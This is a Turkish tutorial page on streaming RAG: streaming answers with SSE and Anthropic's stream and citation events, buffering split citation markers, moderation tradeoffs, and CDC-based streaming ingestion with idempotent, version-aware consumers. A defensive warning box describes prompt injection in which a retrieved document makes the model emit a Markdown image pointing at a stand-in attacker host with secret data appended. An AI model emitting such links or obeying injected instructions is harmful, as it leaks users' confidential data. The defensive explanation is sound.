---
title: Akışlı RAG (Streaming RAG)
description: "Akışlı RAG'in iki anlamı: cevabı token token kullanıcıya akıtmak (ilk token süresi, sunucu gönderimli olaylar, Anthropic'in akış olayları ve citations_delta, parçalara bölünmüş atıfları ayrıştırmak, akışta denetim ve Markdown ile veri sızdırma) ve sürekli gelen veriyi indekse almak (değişiklik yakalama, kuyruk, sıra dışı ve tekrarlanan olaylar, veri alım gecikmesi)."
---

# Akışlı RAG (Streaming RAG)

"Akışlı RAG" iki farklı şey için kullanılır ve bu sayfa ikisini de anlatır. Birinci anlamı cevabın akışıdır: model cevabı token token üretirken her token'ı hemen kullanıcıya göndermek. İkinci anlamı verinin akışıdır: destek talepleri, sohbet mesajları ya da veritabanı değişiklikleri gibi durmadan gelen veriyi, gece toplu bir işi beklemeden indekse almak. İkisi aynı adı paylaşır ama farklı sorunları çözer; birincisi kullanıcının beklediği süreyi, ikincisi indeksin ne kadar eski kaldığını kısaltır.

::: info Bu konuda
- İki anlam: cevabın akışı ve verinin akışı
- Cevabı akıtmak: ilk token süresi ve RAG'de kaynakların önden gönderilmesi
- Sunucu gönderimli olaylar ve sağlayıcıların akış olayları
- Geç gelen ve bölünmüş atıflar
- Akışta denetim, hatalar ve güvenlik
- Sürekli gelen veriyi indekse almak: değişiklik yakalama ve kuyruk
- Sıra dışı ve tekrarlanan olaylar, veri alım gecikmesi
:::

## İki anlam

| | Cevabın akışı | Verinin akışı |
| --- | --- | --- |
| Neyi akıtır? | Modelin ürettiği token'ları, kullanıcıya | Kaynaklardaki değişiklikleri, indekse |
| Hangi hatta? | Üretim hattı | Veri alım (indeksleme) hattı |
| Neyi kısaltır? | Kullanıcının ilk sözcüğü görene kadar beklediği süre | Bir değişikliğin aranabilir olmasına kadar geçen süre |
| Başlıca zorluk | Atıflar, denetim ve hatalar akışın ortasında gelir | Olaylar tekrar ya da sıra dışı gelebilir |

İkinci anlam, [Gerçek zamanlı RAG](./real-time-rag) konusuyla yakından ilişkilidir. Fark şudur: burada verinin indekse sürekli alınmasını anlatıyoruz; gerçek zamanlı RAG ise saniyeler içinde değişen veri için tazelik hedeflerini ve indekslemek yerine canlı bir API çağırmanın ne zaman gerektiğini anlatır.

## Cevabı akıtmak

Bir LLM cevabı tek seferde üretmez; her adımda bir token üretir ve onu bağlama ekleyip bir sonrakine geçer. Bu, [Özbağlanımlı modelleme](../10-large-language-models/autoregressive-modeling) konusunda anlatıldı. Akış (**streaming**) kapalıyken sunucu bütün token'ların bitmesini bekler ve cevabı tek parça halinde gönderir. Akış açıkken her token ya da birkaç token'lık her grup üretildiği anda gönderilir.

Toplam süre değişmez. Değişen, kullanıcının ilk sözcüğü görme anıdır. Buna ilk token süresi (**time to first token**, **TTFT**) denir. Uzun cevaplarda fark çok büyüktür. Aşağıdaki kod tamamen **varsayımsal** sürelerle bunu hesaplıyor: getirme 120 ms, yeniden sıralama 180 ms, modelin ilk token'ı üretmesi 450 ms, sonra 300 token'ın her biri 25 ms.

```python
# Bütün süreler varsayımsaldır (milisaniye).
getirme, yeniden_siralama, ilk_token = 120, 180, 450
token_sayisi, token_basina = 300, 25

hazirlik = getirme + yeniden_siralama
ilk_metin = hazirlik + ilk_token
toplam = ilk_metin + token_sayisi * token_basina

print(f"kaynak listesi hazır     : {hazirlik:>5} ms")
print(f"akışlı: ilk sözcük       : {ilk_metin:>5} ms")
print(f"akışsız: ilk sözcük      : {toplam:>5} ms")
print(f"cevabın tamamı (ikisinde): {toplam:>5} ms")
```

```text
kaynak listesi hazır     :   300 ms
akışlı: ilk sözcük       :   750 ms
akışsız: ilk sözcük      :  8250 ms
cevabın tamamı (ikisinde):  8250 ms
```

Akışsız cevapta kullanıcı 8,25 saniye boş bir ekrana bakıyor. Akışlı cevapta ilk sözcük 0,75 saniyede geliyor. Asıl RAG'e özgü satır ise ilk satır: kaynak listesi, model daha hiçbir şey üretmeden, 300 ms'de hazır. Getirme modelden önce çalıştığı için hangi belgelerin bulunduğunu biliyorsunuz. Bu listeyi ("3 kaynak bulundu: İzin yönetmeliği, ...") ve "aranıyor", "kaynaklar okunuyor" gibi durum mesajlarını cevaptan önce gönderebilirsiniz. Kullanıcı böylece sistemin çalıştığını ve neye dayandığını erkenden görür.

<RagStreamingRagAnswerTimelineDiagram />

Bir ayrıntıya dikkat edin: önden gönderdiğiniz liste "bulunan" kaynaklardır, "kullanılan" kaynaklar değil. Modelin cevapta hangilerine gerçekten atıf yaptığı ancak üretim ilerledikçe belli olur. Arayüzde bu ikisini ayırın; örneğin bulunan kaynakları soluk, atıf alanları belirgin gösterin. Bu ayrım [Kaynak gösterme](./source-attribution) konusunun da temelidir.

::: tip Akılda tutun
Akış toplam süreyi değil, kullanıcının ilk şeyi görme süresini kısaltır. RAG'de getirme modelden önce bittiği için kaynak listesini ve durum mesajlarını cevaptan önce gönderebilirsiniz.
:::

## Sunucu gönderimli olaylar

Tarayıcıya akış göndermenin en yaygın yolu sunucu gönderimli olaylardır (**server-sent events**, **SSE**). Sunucu, `text/event-stream` türünde bir HTTP cevabı açar ve bağlantıyı kapatmadan satır satır yazar. MDN belgelerine göre her mesaj `event`, `data`, `id` ve `retry` gibi alanlardan oluşur, her alan kendi satırındadır ve mesajlar boş bir satırla ayrılır. Tarayıcıdaki `EventSource` nesnesi bağlantı koparsa yeniden bağlanır. Aynı belgeler bir sınırlamayı da not eder: HTTP/2 kullanılmadığında tarayıcı başına ve alan adı başına açık bağlantı sayısı 6 ile sınırlıdır; HTTP/2'de bu sayı sunucuyla pazarlık edilir ve varsayılanı 100'dür.

LLM sağlayıcıları da akışı genellikle SSE ile gönderir. Anthropic'in Messages API belgelerine göre (Aralık 2026), `"stream": true` ile açılan bir akışta olaylar şu sırayla gelir:

1. `message_start`: içeriği boş bir mesaj nesnesi.
2. Her içerik bloğu için bir `content_block_start`, sıfır ya da daha fazla `content_block_delta` ve bir `content_block_stop`.
3. Bir ya da daha fazla `message_delta`: mesajın üst düzey alanlarındaki değişiklikler (durma nedeni, token sayıları gibi).
4. Son olarak `message_stop`.

Araya istenen sayıda `ping` olayı ve hata durumunda `error` olayı girebilir. Belgeler, yoğun dönemlerde akış içinde `overloaded_error` gelebileceğini ve ileride yeni olay türleri eklenebileceği için kodunuzun tanımadığı olay türlerini sorunsuz geçmesi gerektiğini yazar. Metin, `content_block_delta` olaylarının içinde `text_delta` türünde parçalar halinde gelir.

## Geç gelen ve bölünmüş atıflar

Atıflar akışta en çok sorun çıkaran kısımdır. Model önce iddiayı, sonra atfı yazar; atıf ancak iddia bittiğinde gelir. Sağlayıcının yerleşik atıf özelliğini kullanıyorsanız atıflar ayrı olaylar olarak gelir. Anthropic'in atıf belgelerine göre (Aralık 2026) akışlı cevaplarda atıflar, `content_block_delta` olaylarının içinde `citations_delta` türünde gelir ve her biri o anki metin bloğunun atıf listesine eklenecek tek bir atıf taşır. Yani metin önce gelir, onu destekleyen atıf hemen arkasından.

Atıfları kendiniz, prompt'ta istediğiniz bir biçimle ürettiriyorsanız (örneğin `[1]` gibi numaralar), daha zor bir sorunla karşılaşırsınız: token'lar atıf işaretinin ortasından bölünebilir. `[` bir parçada, `5]` sonrakinde gelebilir. Bu parçaları geldikleri gibi ekrana basarsanız, kullanıcı bir an yarım bir köşeli parantez görür; atıfları sonradan ayrıştırmak da zorlaşır. Atıf biçimlerinin ayrıntısı [Atıf üretme](./citation-generation) konusunda.

Aşağıdaki kodda `sahte_llm_akisi` gerçek bir model değil, **sahte bir modeldir**: önceden yazılmış bir cevabı 7 karakterlik parçalar halinde veriyor. `atifli_akis` ise bu parçaları okuyup üç tür olay üretiyor: `metin`, `atif` ve `gecersiz_atif`. Bir `[` gördüğünde, kapanan `]` gelene kadar o kısmı tamponda (**buffer**) tutuyor. Atıf numarası getirilen kaynaklar arasında yoksa geçersiz sayıyor.

```python
def sahte_llm_akisi():
    # Sahte model: önceden yazılmış bir cevabı 7 karakterlik parçalar halinde verir.
    cevap = "İzin talebi portaldan açılır [1]. Yönetici onayı gerekir [2]. Onay en geç 3 iş günü sürer [5]."
    for i in range(0, len(cevap), 7):
        yield cevap[i:i + 7]


def atifli_akis(parcalar, gecerli_kimlikler):
    tampon = ""
    for parca in parcalar:
        tampon += parca
        while tampon:
            ac = tampon.find("[")
            if ac == -1:
                yield ("metin", tampon)
                tampon = ""
            elif ac > 0:
                yield ("metin", tampon[:ac])
                tampon = tampon[ac:]
            else:
                kapa = tampon.find("]")
                if kapa == -1:
                    break  # atıf yarım kaldı, sonraki parçayı bekle
                numara = tampon[1:kapa]
                tur = "atif" if numara.isdigit() and int(numara) in gecerli_kimlikler else "gecersiz_atif"
                yield (tur, numara)
                tampon = tampon[kapa + 1:]
    if tampon:
        yield ("metin", tampon)


print("ham parçalar:", list(sahte_llm_akisi())[11:14])

ekran = ""
for tur, deger in atifli_akis(sahte_llm_akisi(), gecerli_kimlikler={1, 2, 3}):
    if tur == "metin":
        ekran += deger
    elif tur == "atif":
        ekran += f"[kaynak {deger}]"
    else:
        print("uyarı: listede olmayan atıf ->", deger)
        ekran += "[kaynak doğrulanamadı]"
print(ekran)
```

```text
ham parçalar: ['ş günü ', 'sürer [', '5].']
uyarı: listede olmayan atıf -> 5
İzin talebi portaldan açılır [kaynak 1]. Yönetici onayı gerekir [kaynak 2]. Onay en geç 3 iş günü sürer [kaynak doğrulanamadı].
```

Ham parçalar sorunu gösteriyor: `[5]` işareti `'sürer ['` ve `'5].'` parçalarına bölünmüş. `atifli_akis` ilk parçadaki `[`'i görünce `kapa == -1` dalına düştü ve bekledi; ikinci parça gelince işareti bütün olarak okudu. Metin ise beklemeden aktı: `[` öncesindeki `'sürer '` hemen gönderildi. Tampon yalnızca atıf işaretini tutuyor, cevabın geri kalanını değil.

Getirilen kaynaklar 1, 2 ve 3 numaralıydı. Model 5 numarayı uydurdu; ayrıştırıcı bunu yakaladı ve kullanıcıya "doğrulanamadı" olarak gösterdi. Bu, akıştaki atıf denetiminin en ucuz biçimidir: numaranın var olup olmadığına bakar. Atfın gerçekten iddiayı destekleyip desteklemediğini ise cümle bitmeden bilemezsiniz. O denetim cümle sonunda ya da cevap bittikten sonra yapılır; nasıl ölçüldüğü [Atıf doğruluğu](./citation-accuracy) konusunda.

::: tip Akılda tutun
Akışta metni beklemeden gönderin, atıf işaretlerini tamamlanana kadar tamponda tutun. Var olmayan kaynağa yapılan atfı akış sırasında yakalayın; atfın içeriği destekleyip desteklemediğini cümle bitince denetleyin.
:::

## Akışta denetim ve hatalar

Akışın bedeli şudur: gönderilen token geri alınamaz. Akışsız bir sistemde cevabı kullanıcıya göstermeden önce bütünüyle denetleyebilirsiniz: dayanaklılık kontrolü, kişisel veri taraması, yasaklı içerik filtresi. Akışlı sistemde bu denetimler ya token'lar akarken çalışmalı ya da bir miktar tamponlamayla yapılmalıdır. Aynı çatışma durdurma dizilerinde de görülür; [Durdurma dizileri](../10-large-language-models/stop-sequences) konusunda anlatıldı.

Pratikte üç yol vardır:

- **Token düzeyinde akış:** En düşük gecikme. Denetim yalnızca sonradan yapılabilir; sorun bulunursa cevap ekranda "geri çekildi" diye işaretlenir. Düşük riskli içerik için uygundur.
- **Cümle düzeyinde akış:** Sunucu token'ları bir cümle bitene kadar tutar, cümleyi denetler, sonra gönderir. Gecikme bir cümle kadar artar; karşılığında her cümle gösterilmeden önce atıf ve içerik denetiminden geçer.
- **Akışsız:** Hukuk, sağlık ya da finans gibi yanlış bir cümlenin bir an bile görünmemesi gereken alanlarda. Bu alanların gereksinimleri [Alana özgü RAG](./domain-specific-rag) konusunda.

::: warning Yarım kalan akış
Bir akış ortasında kesilebilir: ağ kopar, sağlayıcı aşırı yük hatası döner ya da kullanıcı sayfayı kapatır. Kullanıcı o ana kadar gelen yarım cevabı görmüştür. Arayüzde yarım kalan cevabı açıkça "tamamlanmadı" diye işaretleyin, yeniden deneme seçeneği sunun ve yarım cevabı hiçbir zaman önbelleğe ya da sohbet geçmişine tam bir cevap gibi kaydetmeyin.
:::

::: danger Akışta Markdown ile veri sızdırma
Getirilen bir belgenin içine gizlenmiş bir talimat, modelden `![](https://saldirgan.example/p?veri=...)` biçiminde bir Markdown görseli yazmasını isteyebilir; adresin sonuna da bağlamdaki gizli bilgiyi ekletir. Akışlı bir arayüz, Markdown'ı token'lar geldikçe işlerse tarayıcı bu görseli hemen yüklemeye çalışır ve bilgi, siz cevabı denetleyemeden saldırganın sunucusuna gider. Model çıktısındaki dış görselleri hiç yüklemeyin ya da yalnızca izin verdiğiniz alan adlarından yükleyin. Bağlantıları tıklanmadan açmayın ve Markdown'ı işlerken bu kuralı her parçaya uygulayın. Böylece talimatı yerleştiren kişi modeli kandırsa bile, verinin dışarı çıkacağı kanal kapalı kalır. Saldırının gerçek örnekleri [İstem enjeksiyonu](../15-prompt-engineering/prompt-injection) konusunda anlatılıyor.
:::

## Sürekli gelen veriyi indekse almak

Şimdi ikinci anlama geçelim. Klasik bir RAG hattında indeks, belirli aralıklarla çalışan toplu bir işle güncellenir: her gece bütün değişen belgeler okunur, parçalanır, gömülür ve yazılır. Bu yaklaşımın ayrıntıları [Veri alımı](./data-ingestion) ve [Artımlı indeksleme](./incremental-indexing) konularında. Destek talepleri, sohbet kayıtları ya da ürün yorumları gibi sürekli değişen kaynaklarda ise bir gece beklemek fazla uzundur. Saat 10'da kapanan bir talep, gece yarısına kadar "açık" diye cevaplanır.

Akışlı veri alımında (**streaming ingestion**) her değişiklik oluştuğu anda bir olay (**event**) olarak yakalanır ve hatta gönderilir. Kaynak bir veritabanıysa en yaygın yol değişiklik yakalamadır (**change data capture**, **CDC**). Veritabanları her değişikliği önce bir işlem günlüğüne yazar (PostgreSQL'de WAL, MySQL'de binlog). CDC aracı bu günlüğü okur ve her satır değişikliğini bir olaya çevirir. Böylece uygulama koduna dokunmadan bütün değişiklikler yakalanır.

Debezium bu işi yapan açık kaynak bir araçtır. Belgelerine göre (sürüm 3.7), en yaygın kurulumu Kafka Connect üzerindedir: MySQL bağlayıcısı binlog'u, PostgreSQL bağlayıcısı mantıksal çoğaltma akışını okur ve değişiklikleri Kafka konularına (**topic**) yazar; varsayılan olarak her tablo kendi konusuna gider. Kafka kullanmak istemeyenler için olayları başka mesajlaşma sistemlerine gönderen Debezium Server ve kendi Java uygulamanızın içinde çalışan gömülü bir motor da vardır.

<RagStreamingRagIngestionFlowDiagram />

Kuyruğun öbür ucunda bir tüketici (**consumer**) çalışır. Her olay için belgenin yeni metnini parçalar, gömme vektörlerini hesaplar, belgenin eski parçalarını siler ve yenilerini yazar. Bu adımların kendisi [Belge güncelleme](./document-updates) ve [Belge silme](./document-deletion) konularında anlatıldı. Akışlı veri alımına özgü olan, olayların kendisiyle ilgili iki sorundur.

## Sıra dışı ve tekrarlanan olaylar

Dağıtık sistemlerde bir olayın tam olarak bir kez ve doğru sırada geleceğine güvenemezsiniz. Tüketici bir olayı işledikten sonra, bunu kuyruğa bildiremeden çökerse olay yeniden gelir. Birden çok bölüm ya da yeniden deneme varsa, eski bir güncelleme yenisinden sonra gelebilir. Tüketicinin iki özelliği olmalıdır:

- **Eş güçlü (idempotent):** Aynı olayı iki kez işlemek, bir kez işlemekle aynı sonucu vermelidir.
- **Sürüme duyarlı:** Eski bir olay, daha yeni bir durumun üzerine yazmamalıdır. Silinen bir belge, geç gelen eski bir güncellemeyle geri dirilmemelidir.

Aşağıdaki kod, bir destek talebi sisteminden gelen yedi olayı işliyor. Her olayın bir sürüm numarası var; gerçek sistemlerde bu, kaynaktaki bir sürüm alanı ya da işlem günlüğündeki konum olabilir. Tüketici her belge için işlediği en yüksek sürümü saklıyor; bu kayıt silmelerde de tutuluyor.

```python
# Değişiklik olayları: (işlem, belge, sürüm, metin). Sıra, kuyruktan geliş sırasıdır.
olaylar = [
    ("olustur", "t-101", 1, "Yazıcı kağıt sıkıştırıyor."),
    ("guncelle", "t-101", 3, "Yazıcı değiştirildi, talep kapandı."),
    ("guncelle", "t-101", 2, "Teknisyen yönlendirildi."),          # geç geldi
    ("guncelle", "t-101", 3, "Yazıcı değiştirildi, talep kapandı."),  # tekrar geldi
    ("olustur", "t-102", 1, "VPN bağlantısı kopuyor."),
    ("sil", "t-102", 2, None),
    ("guncelle", "t-102", 1, "VPN bağlantısı kopuyor, acil."),       # silinmiş belgeyi diriltmeye çalışıyor
]

indeks = {}         # belge -> metin (gerçekte parçalar ve vektörler)
son_surum = {}      # belge -> işlenen en yüksek sürüm (silmeler dahil)


def isle(islem, belge, surum, metin):
    if surum <= son_surum.get(belge, 0):
        return "atlandı (eski ya da tekrar)"
    son_surum[belge] = surum
    if islem == "sil":
        indeks.pop(belge, None)
        return "silindi"
    indeks[belge] = metin  # gerçekte: parçala, göm, eski parçaları sil, yenilerini yaz
    return "yazıldı"


for olay in olaylar:
    print(f"{olay[0]:8} {olay[1]} s{olay[2]}: {isle(*olay)}")
print(indeks)
```

```text
olustur  t-101 s1: yazıldı
guncelle t-101 s3: yazıldı
guncelle t-101 s2: atlandı (eski ya da tekrar)
guncelle t-101 s3: atlandı (eski ya da tekrar)
olustur  t-102 s1: yazıldı
sil      t-102 s2: silindi
guncelle t-102 s1: atlandı (eski ya da tekrar)
{'t-101': 'Yazıcı değiştirildi, talep kapandı.'}
```

Üç olay atlandı ve üçü de doğru bir karardı. Sürüm 2, sürüm 3'ten sonra geldi; işlenseydi kapanmış talep yeniden "teknisyen yönlendirildi" durumuna dönerdi. Sürüm 3'ün tekrarı atlandı; işlenseydi aynı belge gereksiz yere yeniden gömülürdü. Son olay en tehlikelisiydi: silinmiş t-102'yi eski bir metinle geri getirecekti. `son_surum` kaydı silmeden sonra da tutulduğu için bu engellendi. Bu kayda mezar taşı (**tombstone**) denir: belge gitmiştir ama "şu sürümde silindi" bilgisi kalır.

::: warning Gömme maliyeti olay sayısıyla büyür
Akışlı alımda her küçük düzenleme bir gömme çağrısıdır. Bir belge bir dakikada on kez kaydedilirse on kez gömülür. Olayları belge başına kısa bir süre (örneğin birkaç saniye) bekletip yalnızca son sürümü işlemek, yani küçük gruplar halinde toplamak (**micro-batching**), maliyeti düşürür. Bekleme süresi tazelik hedefinizden kısa olmalıdır. Değişmeyen parçaları yeniden gömmemek için içerik özetiyle karşılaştırma yapın; bu, [RAG'de önbellekleme](./rag-caching) konusundaki gömme önbelleğinin işidir.
:::

## Veri alım gecikmesini ölçmek

Akışlı alımın amacı tazeliktir, bu yüzden ölçülmesi gereken ilk şey veri alım gecikmesidir (**ingestion lag**): bir değişikliğin kaynakta yapıldığı an ile indekste aranabilir olduğu an arasındaki süre. Bunu ölçmek için her olaya kaynaktaki değişiklik zamanını ekleyin ve indekse yazma tamamlandığında farkı kaydedin. Ortalamaya değil yüzdelik dilimlere bakın (p50, p95, p99): kullanıcıyı ortalama gecikme değil, en kötü günlerdeki gecikme rahatsız eder. Yüzdelik dilimlerle ölçüm [İndeks gecikmesi](../16-embeddings-and-vector-databases/index-latency) konusunda anlatıldı.

Gecikmenin bir kısmı sizin kodunuzda değil, indeksin kendisindedir. Birçok arama sistemi yazılan veriyi hemen değil, bir yenileme ya da birleştirme adımından sonra aranabilir yapar. Bu ayrıntılar ve bir tazelik hedefinin nasıl konacağı [Gerçek zamanlı RAG](./real-time-rag) konusunda.

::: tip Akılda tutun
Akışlı veri alımında tüketiciyi eş güçlü ve sürüme duyarlı yazın; silmeleri mezar taşıyla hatırlayın. Değişiklik anından aranabilir olma anına kadar geçen süreyi yüzdelik dilimlerle ölçün.
:::

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| Akış | streaming | Cevabın ya da verinin parça parça, oluştukça gönderilmesi. |
| İlk token süresi | time to first token (TTFT) | İstekten kullanıcının ilk token'ı görmesine kadar geçen süre. |
| Sunucu gönderimli olaylar | server-sent events (SSE) | Sunucunun açık bir HTTP bağlantısı üzerinden olay olay veri gönderdiği biçim. |
| Tampon | buffer | Gönderilmeden önce geçici olarak tutulan veri. |
| Akışlı veri alımı | streaming ingestion | Değişiklikleri oluştukları anda indekse almak. |
| Değişiklik yakalama | change data capture (CDC) | Veritabanının işlem günlüğünden değişiklikleri olay olarak okumak. |
| Tüketici | consumer | Kuyruktaki olayları okuyup işleyen program. |
| Eş güçlü | idempotent | Birden çok kez uygulandığında bir kez uygulanmış gibi sonuç veren. |
| Mezar taşı | tombstone | Silinen bir kaydın silindiğini ve hangi sürümde silindiğini hatırlayan iz. |
| Veri alım gecikmesi | ingestion lag | Değişiklik anı ile aranabilir olma anı arasındaki süre. |

## Özet

::: tip Özet
- "Akışlı RAG" iki anlama gelir: cevabı token token kullanıcıya akıtmak ve sürekli gelen veriyi indekse almak.
- Cevap akışı toplam süreyi değil, ilk token süresini kısaltır. RAG'de kaynak listesi modelden önce hazır olduğu için önden gönderilebilir; ama "bulunan" ile "atıf yapılan" kaynakları ayırın.
- Anthropic'in akışında (Aralık 2026) metin `text_delta`, atıflar `citations_delta` olarak `content_block_delta` olaylarının içinde gelir.
- Kendi atıf işaretlerinizi kullanıyorsanız işaretler parçalara bölünebilir; metni akıtın, işareti tamamlanana kadar tamponlayın, var olmayan kaynağa atfı hemen yakalayın.
- Gönderilen token geri alınamaz: yüksek riskli alanlarda cümle düzeyinde ya da akışsız çalışın; model çıktısındaki dış görselleri yüklemeyin.
- Akışlı veri alımında değişiklikler CDC ve bir kuyrukla gelir; tüketiciyi eş güçlü ve sürüme duyarlı yazın, silmeleri mezar taşıyla tutun ve veri alım gecikmesini ölçün.
:::

## Kaynaklar

- [Anthropic belgeleri: Streaming messages](https://platform.claude.com/docs/en/build-with-claude/streaming)
- [Anthropic belgeleri: Citations](https://platform.claude.com/docs/en/build-with-claude/citations)
- [MDN: Using server-sent events](https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events/Using_server-sent_events)
- [Debezium belgeleri: Architecture](https://debezium.io/documentation/reference/stable/architecture.html)
